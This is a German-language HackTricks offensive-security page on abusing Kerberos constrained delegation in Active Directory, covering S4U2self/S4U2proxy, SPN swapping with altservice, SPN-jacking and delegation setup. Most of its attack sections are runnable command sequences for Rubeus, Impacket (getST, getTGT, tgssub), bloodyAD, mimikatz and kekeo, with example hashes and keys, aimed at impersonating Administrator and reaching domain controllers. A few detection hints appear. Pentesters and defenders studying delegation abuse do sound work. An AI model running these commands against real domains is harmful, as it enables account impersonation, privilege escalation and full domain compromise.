# <span class="translation-source-anchor" id="constrained-delegation"></span>Eingeschränkte Delegierung

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>Eingeschränkte Delegierung

Damit kann ein Domänenadministrator einem Computer **erlauben** , sich gegenüber jedem **Dienst** eines Rechners als **Benutzer oder Computer auszugeben** .

- **Service for User to self (_S4U2self_):** Jedes **Dienstkonto, dem ein SPN gehört** , kann normalerweise im Namen eines beliebigen Benutzers ein TGS für sich selbst erhalten. Wenn das Konto in _userAccountControl_ außerdem über [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) verfügt, ist dieses TGS **weiterleitbar**. Dadurch wird der Protokollübergang für die **klassische eingeschränkte Delegierung** unmittelbar nutzbar.
- **Service for User to Proxy (_S4U2proxy_):** Ein **Dienstkonto** kann im Namen eines Benutzers ein TGS für die in **msDS-AllowedToDelegateTo** aufgeführten SPNs erhalten. Das für S4U2Proxy verwendete Ticket als Nachweis muss ein **weiterleitbares** Ticket an den delegierenden Dienst sein: entweder ein echtes, beim Opfer abgefangenes Client-zu-Dienst-Ticket oder eines, das mit **S4U2Self + T2A4D** erzeugt wurde.

**Hinweis**: Wenn ein Benutzer in AD als „_Konto ist vertraulich und kann nicht delegiert werden_“ markiert ist oder Mitglied von **Protected Users** ist, können Sie sich normalerweise **nicht als dieser Benutzer ausgeben** , indem Sie eingeschränkte Delegierung verwenden. Verwenden Sie in modernen Domänen beim Angriff auf Konten mit aktivierter Delegierung vorzugsweise **AES** -Material, statt ausschließlich von RC4 auszugehen.

Das bedeutet: Wenn Sie den **Hash des Dienstkontos kompromittieren** , können Sie sich als **Benutzer ausgeben** und in deren Namen über die angegebenen Rechner **Zugriff** auf jeden **Dienst** erhalten (mögliche **Rechteausweitung**).

Außerdem haben Sie **nicht nur Zugriff auf den Dienst, als den sich der Benutzer ausgeben kann, sondern auch auf jeden anderen Dienst** , da der SPN (der angeforderte Dienstname) nicht überprüft wird (dieser Teil des Tickets ist nicht verschlüsselt/signiert). Wenn Sie also Zugriff auf den **CIFS-Dienst** haben, können Sie beispielsweise mit dem Flag `/altservice` in Rubeus auch auf den **HOST-Dienst** zugreifen. Dieselbe Schwachstelle beim Austausch von SPNs wird von **Impacket getST -altservice** und anderen Tools ausgenutzt.

Für einen **DCSync**-Angriff wird außerdem **LDAP-Dienstzugriff auf einem DC** benötigt.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**Hinweis für Operatoren:** Verlassen Sie sich bei der Überprüfung von **gMSA/sMSA** nicht allein auf Screenshots aus **ADUC** oder BloodHound. Bei diesen Konten ist die übliche Registerkarte „Delegierung“ häufig ausgeblendet. Ermitteln Sie daher die Rohwerte der Attribute **`userAccountControl`** und **`msDS-AllowedToDelegateTo`** direkt.

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>Protokollübergang oder eingeschränkte Delegierung nur mit Kerberos

Wenn das kompromittierte Konto über **T2A4D** verfügt, können Sie normalerweise die gesamte Kette **`S4U2Self -> S4U2Proxy`** allein mit dem Dienstschlüssel/TGT durchlaufen.<sup>[[2]](#references)</sup>

Wenn es nur über **`msDS-AllowedToDelegateTo`** verfügt (der klassische Modus **„Nur Kerberos verwenden“** ), kann die Delegierung weiterhin ausnutzbar sein. Das Ticket als Nachweis für S4U2Proxy muss jedoch ein **weiterleitbares Benutzer-zu-Dienst-Ticket** für den delegierenden Dienst sein. Eine Möglichkeit ist, ein Opfer-TGS aus **LSASS/ccache** abzufangen und in die zweite Phase einzuspeisen (`/tgs:` in Rubeus). Ein **nicht weiterleitbares** S4U2Self-Ticket reicht für die klassische eingeschränkte Delegierung **nicht** aus. Wenn dies Ihr einziges Ticket als Nachweis ist, prüfen Sie stattdessen die [ressourcenbasierte eingeschränkte Delegierung](resource-based-constrained-delegation.md).<sup>[[2]](#references)</sup>

Eine weitere Möglichkeit unter bestimmten Bedingungen ist ein erster [RBCD](resource-based-constrained-delegation.md)-Hop zum delegierenden Dienst: Erzeugt dieser ein **weiterleitbares** Ticket für den vorgesehenen Benutzer und Dienst, kann dieses Ticket als Nachweis für einen späteren S4U2Proxy-Hop nur mit Kerberos getestet werden. Überprüfen Sie die Flags des ersten Tickets, den SPN des delegierenden Dienstes, dessen Zulassungsliste für Ziele sowie etwaige Delegierungseinschränkungen des Benutzers. Die Kontrolle über ein RBCD-Attribut allein belegt nicht, dass der zweite Hop möglich ist.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>Hinweise zur domänenübergreifenden eingeschränkten Delegierung (ab 2025)

Seit **Windows Server 2012/2012 R2** unterstützt der KDC **eingeschränkte Delegierung über Domänen-/Forestgrenzen hinweg** mithilfe von S4U2Proxy-Erweiterungen. Moderne Versionen (Windows Server 2016–2025) behalten dieses Verhalten bei und fügen zwei PAC-SIDs hinzu, die den Protokollübergang signalisieren:<sup>[[1]](#references)</sup>

- `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**), wenn sich der Benutzer normal authentifiziert hat.
- `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**), wenn ein Dienst die Identität per Protokollübergang bestätigt hat.

Wenn ein Protokollübergang domänenübergreifend verwendet wird, sollte sich `SERVICE_ASSERTED_IDENTITY` in der PAC befinden; dies bestätigt, dass der S4U2Proxy-Schritt erfolgreich war.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Impacket- / Linux-Tools (altservice und vollständiges S4U)

Aktuelle Impacket-Versionen (0.11.x+) bieten dieselbe S4U-Kette und denselben SPN-Austausch wie Rubeus:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

Wenn Sie zuerst das Benutzer-ST fälschen möchten (z. B. nur mit einem Offline-Hash), kombinieren Sie **ticketer.py** mit **getST.py** für S4U2Proxy. `tgssub.py` ist ebenfalls nützlich, wenn Sie bereits einen funktionierenden ccache haben und nur die Dienstklasse für denselben Host austauschen müssen. Aktuelle Eigenheiten finden Sie im offenen Impacket-Issue #1713 (KRB_AP_ERR_MODIFIED, wenn das gefälschte ST nicht zum SPN-Schlüssel passt).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN-Jacking: Umleiten eines Ziels für eingeschränkte Delegierung

Bei der klassischen eingeschränkten Delegierung wird ein **SPN-String** in `msDS-AllowedToDelegateTo` autorisiert, keine unveränderliche Ziel-SID. Während S4U2Proxy ermittelt der KDC das Konto, dem dieser SPN derzeit gehört, und verschlüsselt das Dienstticket mit dem Langzeitschlüssel dieses Kontos. Daher kann die Kontrolle über das delegierende Konto in Verbindung mit `WriteSPN`-Berechtigungen für ein anderes Dienst- oder Computerkonto eine unveränderte Delegierungseinschränkung umleiten, ohne `SeEnableDelegationPrivilege` zu benötigen.<sup>[[5]](#references)[[6]](#references)</sup>

Es gibt zwei Varianten:<sup>[[5]](#references)</sup>

- **Ghost-SPN-Jacking:** Der zulässige SPN ist verwaist, weil sein früherer Besitzer gelöscht oder umbenannt wurde oder der SPN entfernt wurde. Fügen Sie ihn direkt zum gewünschten Zielkonto hinzu.
- **Live-SPN-Jacking:** Der SPN gehört weiterhin einem Quellkonto. Die Validierung auf doppelte SPNs verhindert normalerweise das Eintragen beim Ziel; daher ist `WriteSPN` für beide Objekte erforderlich: Entfernen Sie den SPN von der Quelle, fügen Sie ihn dem Ziel hinzu, beziehen Sie das Ticket und stellen Sie die ursprüngliche Registrierung wieder her.

Der folgende abstrahierte Linux-Ablauf verschiebt einen zulässigen SPN, führt S4U als kompromittierter delegierender Prinzipal aus und schreibt den Dienstnamen des Tickets so um, dass er einem brauchbaren Dienst auf dem neuen Ziel entspricht.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` ist der zweite, separate Mechanismus. Das S4U2Proxy-Ticket wurde für das Konto verschlüsselt, dem jetzt `$DELEGATED_SPN` gehört. Da der Ticketdienstname (`sname`) außerhalb des verschlüsselten Ticketinhalts liegt, können Tools eine andere Dienstklasse oder einen anderen Hostnamen einsetzen, dessen Dienst denselben Kontoschlüssel verwendet. SPN-Jacking ändert zunächst, **welcher Kontoschlüssel** das Ticket schützt, während die Ersetzung der Dienstklasse ändert, **wo dieses Ticket vorgelegt wird**.<sup>[[5]](#references)[[6]](#references)</sup>

Bei Live-Jacking sollten Sie die beiden LDAP-Schreibvorgänge unmittelbar nach dem Abrufen des Tickets rückgängig machen, um den legitimen Dienst nicht zu beeinträchtigen. Suchen Sie auf Domänencontrollern mit aktivierter Überwachung von Computerkonten nach dem Sicherheitsereignis **4742** , bei dem `servicePrincipalName` von einem Computer entfernt und kurz darauf einem anderen hinzugefügt wird – besonders, wenn sich der SPN-Hostname von `dNSHostName` des Ziels unterscheidet. Korrelieren Sie dies mit Ereignis **4769**: Bei S4U2Self wird dasselbe Konto als Client und Dienst angegeben, während S4U2Proxy **Transited Services** befüllt.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>Delegierung für ein kontrolliertes Konto konfigurieren

Dieser Weg erfordert **effektive Schreibberechtigungen** für die Delegierungsattribute des Computer- oder Dienstkontos (z. B. `GenericAll` oder `WriteDACL` mit anschließender Änderung der ACL) **und** das Benutzerrecht `SeEnableDelegationPrivilege` für das Konto, das die LDAP-Änderung vornimmt. Microsoft verlangt dieses Privileg, wenn `msDS-AllowedToDelegateTo` geändert wird; Objektsteuerungsrechte allein umgehen diese Anforderung nicht. Prüfen Sie beide Voraussetzungen, bevor Sie einen LDAP-Client wie **bloodyAD** verwenden, um die Protokollübergangsdelegierung festzulegen Delegierung.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

Ein vorhandenes Computerkonto kann auch dann infrage kommen, wenn `ms-DS-MachineAccountQuota` null ist; dieses Kontingent beschränkt den standardmäßigen Weg zum Erstellen neuer Computerkonten, nicht die Rechte an einem vorhandenen Objekt. Um die konfigurierte Delegierung zu verwenden, benötigen Sie außerdem Zugriff auf den Schlüssel oder das Kennwort des delegierenden Kontos, einen gültigen Dienstprinzipalnamen und ein Zielbenutzerkonto, dessen Anmeldedaten delegiert werden dürfen. Diese Bedingungen und der effektive Verzeichniszugriff müssen getrennt überprüft werden.

- Schritt 1: **TGT des zulässigen Dienstes abrufen**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> Es gibt **andere Möglichkeiten, ein TGT-Ticket** oder den **RC4** - oder **AES256** -Schlüssel zu erhalten, ohne auf dem Computer SYSTEM zu sein, etwa über den Printer Bug und uneingeschränkte Delegierung, NTLM-Relaying und den Missbrauch von Active Directory Certificate Services.
>
> **Allein mit diesem TGT-Ticket (oder dem Hash) können Sie diesen Angriff ausführen, ohne den gesamten Computer zu kompromittieren.**

- Schritt 2: **TGS für den Dienst abrufen und dabei den Benutzer imitieren**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**Weitere Informationen auf ired.team.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) und [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Übersicht über die eingeschränkte Kerberos-Delegierung (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Delegierung mit Impacket missbrauchen (Teil 2): Eingeschränkte Delegierung (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Eingeschränkte Kerberos-Delegierung (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity hat die Domäne zerstört: Ein offensiver Überblick über Kerberos (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir – SPN-Jacking: Ein Sonderfall des WriteSPN-Missbrauchs](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf – HTB Pirate](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
